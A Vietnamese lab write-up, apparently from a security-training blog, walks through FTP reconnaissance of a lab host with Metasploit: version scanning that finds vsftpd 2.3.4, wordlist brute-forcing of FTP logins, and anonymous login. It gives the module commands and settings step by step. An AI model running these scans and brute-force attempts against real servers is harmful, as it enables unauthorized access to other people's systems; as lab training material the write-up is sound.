---
title: LAB D4 - Analyze lỗ hổng FTP Reconnaissance
date: 2021-06-17
category: LEGAL-HACKING
excerpt: Search ftp type:auxiliary
cover: /images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-60.png
draft: false
---
Msfdb init

Msfconsole -q

Services -p 21

Services -s ftp

Search ftp type:auxiliary

Use auxiliary/scanner/ftp/ftp\_version

Options

Set RHOSTS 10.0.2.7

Options

run

Copy thông vsftpd 2.3.4 để tìm kiếm google.

Back

Use auxiliary/scanner/ftp/ftp\_login

Options

Set BLANK\_PASSWORDS true

Set USER\_AS\_PASD true

Set RHOSTS 10.0.2.7

set USER\_FILE Desktop/ftppass.txt

Wordlist pass download trên internet.(ftp password list ưu tiên github.com)

Option

Run

Chúng ta tìm lỗi hỏng khác.

Search ftp type:auxiliary

Hoặc

Use auxiliary/scanner/ftp\_anonymous

Set RHOSTS 10.0.2.7

Options

Run

Ftp 10.0.2.7

anonymous

anonymous

thực hành:

ta mở teminal khởi chạy msf như sau:

b1.

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-59.png)

b2. Kiểm tra port services p21

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-60.png)

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-61.png)

B3 chú ý 3 modules:

auxiliary/scanner/ftp/anonymous

auxiliary/scanner/ftp/anonymous

auxiliary/scanner/ftp/ftp\_login 

auxiliary/scanner/ftp/ftp\_version

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-62.png)

B4: msf6 > use auxiliary/scanner/ftp/ftp\_version

msf6 auxiliary(scanner/ftp/ftp\_version) > options

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-63.png)

Chúng ta thấy được lỗi ftp có thể khai thác được.

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-64.png)

Chúng ta khai thác lỗi ftp\_login

msf6 auxiliary(scanner/ftp/ftp\_login) > set BLANK\_PASSWORDS true

BLANK\_PASSWORDS => true

msf6 auxiliary(scanner/ftp/ftp\_login) > set USER\_AS\_PASS true

USER\_AS\_PASS => true

msf6 auxiliary(scanner/ftp/ftp\_login) > set RHOSTS 10.0.2.5

RHOSTS => 10.0.2.5

msf6 auxiliary(scanner/ftp/ftp\_login) > options

đổi các giá trị trở về true theo hình:

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-65.png)

Sau khi đổi giá trị trở về true chúng ta set userfile, file worklist chúng ta download trên internet về.

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-66.png)

Chúng ta run để brupforce user và pass.

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-67.png)

Sau khi brup force user và pass chúng ta sẽ không chắc chắn lấy được user và pass vì có những pass rất khó. Quay trở lại chúng ta tiến hành khai thác modules sau:

auxiliary/scanner/ftp/anonymous   đây là tài khoản mặc định chúng ta khai thác:

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-68.png)

msf6 auxiliary(scanner/ftp/ftp\_login) > use auxiliary/scanner/ftp/anonymous

msf6 auxiliary(scanner/ftp/anonymous) > options

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-69.png)

Chạy lệnh run để khai thác:

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-70.png)

Chúng ta thấy được modum này có thể khai thác bằng user và pass là anonymous:

![](/images/lab-d4-analyze-lo-hong-ftp-reconnaissance-anh-71.png)

Ez chúng ta đã vào được ftp.
